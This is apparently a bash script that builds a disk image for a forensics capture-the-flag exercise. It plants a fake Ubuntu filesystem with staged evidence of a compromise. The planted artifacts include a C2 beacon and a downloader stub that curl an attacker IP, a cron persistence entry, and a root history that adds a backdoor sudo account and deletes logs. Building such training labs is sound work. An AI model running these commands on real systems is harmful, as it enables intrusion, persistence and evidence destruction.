#!/bin/bash
set -e

IMG="ctf_disk.img"
IMG_SIZE=1024   # MB total
EFI_SIZE=100    # MB
ROOT_SIZE=900   # MB

# ── 1. Create blank image ──────────────────────────────────────────────
dd if=/dev/zero of=$IMG bs=1M count=$IMG_SIZE status=progress

# ── 2. Partition it (GPT: EFI + Linux) ────────────────────────────────
parted -s $IMG -- \
  mklabel gpt \
  mkpart EFI  fat32  1MiB   101MiB \
  mkpart ROOT ext4   101MiB 100%   \
  set 1 esp on

# ── 3. Mount image as loop device ─────────────────────────────────────
LOOP=$(sudo losetup --find --show --partscan $IMG)
echo "Loop device: $LOOP"
# Partitions will be ${LOOP}p1 and ${LOOP}p2

# ── 4. Format partitions ───────────────────────────────────────────────
sudo mkfs.fat -F32 -n "EFI"   ${LOOP}p1
sudo mkfs.ext4 -L  "ROOT"     ${LOOP}p2

# ── 5. Mount and populate EFI partition ───────────────────────────────
sudo mkdir -p /mnt/ctf_efi
sudo mount ${LOOP}p1 /mnt/ctf_efi

sudo mkdir -p /mnt/ctf_efi/EFI/BOOT
sudo bash -c 'echo "EFI stub - CTF" > /mnt/ctf_efi/EFI/BOOT/README.txt'
# Optional: copy a real grubx64.efi if you have one
# sudo cp /usr/lib/grub/x86_64-efi/grub.efi /mnt/ctf_efi/EFI/BOOT/BOOTX64.EFI

sudo umount /mnt/ctf_efi

# ── 6. Mount and populate Linux root partition ─────────────────────────
sudo mkdir -p /mnt/ctf_root
sudo mount ${LOOP}p2 /mnt/ctf_root

R=/mnt/ctf_root   # shorthand

# Standard Linux directory tree
sudo mkdir -p $R/{bin,boot,dev,etc,home,lib,lib64,media,mnt,opt,proc,root,run,sbin,srv,sys,tmp,usr,var}
sudo mkdir -p $R/usr/{bin,lib,local,sbin,share}
sudo mkdir -p $R/var/{log,tmp,spool,cache,run}
sudo mkdir -p $R/etc/{ssh,cron.d,cron.daily,sudoers.d,network,pam.d,systemd,default}
sudo mkdir -p $R/home/{jwang,jhobberland}
sudo mkdir -p $R/root
sudo chmod 700 $R/root

# /etc files
sudo bash -c "cat > $R/etc/passwd" << 'EOF'
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
jwang:x:1001:1001:J Wang,,,:/home/jwang:/bin/bash
jhobberland:x:1002:1002:J Hobberland,,,:/home/jhobberland:/bin/bash
sshd:x:105:65534::/run/sshd:/usr/sbin/nologin
EOF

sudo bash -c "cat > $R/etc/shadow" << 'EOF'
root:$6$rounds=656000$saltsalt$hashedpassword:19000:0:99999:7:::
jwang:$6$rounds=656000$jwangsalt$hashedjwang:19100:0:99999:7:::
jhobberland:$6$rounds=656000$jhobsalt$hashedjhobberland:19200:0:99999:7:::
EOF
sudo chmod 640 $R/etc/shadow

sudo bash -c "cat > $R/etc/group" << 'EOF'
root:x:0:
sudo:x:27:jwang
users:x:100:jwang,jhobberland
jwang:x:1001:
jhobberland:x:1002:
docker:x:999:jwang
EOF

sudo bash -c "cat > $R/etc/hostname" << 'EOF'
forensics-target
EOF

sudo bash -c "cat > $R/etc/hosts" << 'EOF'
127.0.0.1   localhost
127.0.1.1   forensics-target
192.168.1.1 gateway
192.168.1.50 internal-server
EOF

sudo bash -c "cat > $R/etc/os-release" << 'EOF'
PRETTY_NAME="Ubuntu 22.04.3 LTS"
NAME="Ubuntu"
VERSION_ID="22.04"
VERSION="22.04.3 LTS (Jammy Jellyfish)"
ID=ubuntu
ID_LIKE=debian
HOME_URL="https://www.ubuntu.com/"
EOF

sudo bash -c "cat > $R/etc/ssh/sshd_config" << 'EOF'
Port 22
PermitRootLogin no
PasswordAuthentication yes
PubkeyAuthentication yes
AuthorizedKeysFile .ssh/authorized_keys
EOF

sudo bash -c "cat > $R/etc/crontab" << 'EOF'
SHELL=/bin/sh
PATH=/usr/local/sbin:/usr/local/bin:/sbin:/bin:/usr/sbin:/usr/bin
# m h dom mon dow user  command
17 *  * * *   root  cd / && run-parts --report /etc/cron.hourly
25 6  * * *   root  test -x /usr/sbin/anacron || ( cd / && run-parts --report /etc/cron.daily )
# Suspicious entry (CTF hint):
*/5 * * * *   root  /opt/.hidden/beacon.sh
EOF

# /var/log files
sudo bash -c "cat > $R/var/log/auth.log" << 'EOF'
Jan 15 03:21:44 forensics-target sshd[1337]: Failed password for root from 203.0.113.42 port 44382 ssh2
Jan 15 03:21:47 forensics-target sshd[1337]: Failed password for root from 203.0.113.42 port 44383 ssh2
Jan 15 03:22:01 forensics-target sshd[1338]: Accepted password for jwang from 192.168.1.20 port 51234 ssh2
Jan 15 03:22:01 forensics-target sshd[1338]: pam_unix(sshd:session): session opened for user jwang
Jan 15 03:45:12 forensics-target sudo[2001]: jwang : TTY=pts/0 ; PWD=/home/jwang ; USER=root ; COMMAND=/bin/bash
Jan 15 03:45:12 forensics-target sudo[2001]: pam_unix(sudo:session): session opened for user root
EOF

sudo bash -c "cat > $R/var/log/syslog" << 'EOF'
Jan 15 00:00:01 forensics-target systemd[1]: Started Daily apt download activities.
Jan 15 03:20:00 forensics-target kernel: [UFW BLOCK] IN=eth0 OUT= SRC=203.0.113.42 DST=192.168.1.100 PROTO=TCP DPT=22
Jan 15 03:22:05 forensics-target systemd[1]: Started Session 4 of user jwang.
Jan 15 03:44:00 forensics-target cron[998]: (root) CMD (/opt/.hidden/beacon.sh)
EOF

# Home directories
sudo bash -c "cat > $R/home/jwang/.bash_history" << 'EOF'
ls -la
cd /tmp
wget http://203.0.113.42/payload.sh
chmod +x payload.sh
./payload.sh
cd /opt
mkdir .hidden
cp /tmp/payload.sh /opt/.hidden/beacon.sh
sudo crontab -e
exit
EOF

sudo bash -c "cat > $R/home/jwang/.bashrc" << 'EOF'
# .bashrc
export PATH=$HOME/.local/bin:$PATH
alias ll='ls -alF'
alias la='ls -A'
EOF

sudo mkdir -p $R/home/jwang/.ssh
sudo chmod 700 $R/home/jwang/.ssh

sudo bash -c "cat > $R/home/jhobberland/.bash_history" << 'EOF'
ls
cat /etc/passwd
id
whoami
EOF

sudo bash -c "cat > $R/home/jhobberland/notes.txt" << 'EOF'
TODO:
- Change password (still using default!)
- Ask IT about VPN access
- Meeting at 3pm Friday
EOF

# /root dir
sudo bash -c "cat > $R/root/.bash_history" << 'EOF'
cat /etc/shadow
useradd -m -s /bin/bash backdoor
echo 'backdoor:password123' | chpasswd
usermod -aG sudo backdoor
find / -name "*.log" -delete
history -c
EOF

sudo mkdir -p $R/root/.ssh
sudo chmod 700 $R/root/.ssh

# Hidden payload
sudo mkdir -p $R/opt/.hidden
sudo bash -c "cat > $R/opt/.hidden/beacon.sh" << 'EOF'
#!/bin/bash
# C2 beacon - phones home every 5 min
curl -s http://203.0.113.42:4444/beacon?host=$(hostname)&ts=$(date +%s) > /dev/null 2>&1
EOF
sudo chmod +x $R/opt/.hidden/beacon.sh

# Tmp artifacts
sudo bash -c "cat > $R/tmp/payload.sh" << 'EOF'
#!/bin/bash
# Dropped by attacker - downloader stub
mkdir -p /opt/.hidden
curl http://203.0.113.42/stage2 -o /opt/.hidden/beacon.sh
EOF

sudo umount /mnt/ctf_root

# ── 7. Detach loop device ──────────────────────────────────────────────
sudo losetup -d $LOOP

echo ""
echo "Done! Image created: $IMG"
echo "Partitions:"
parted -s $IMG print
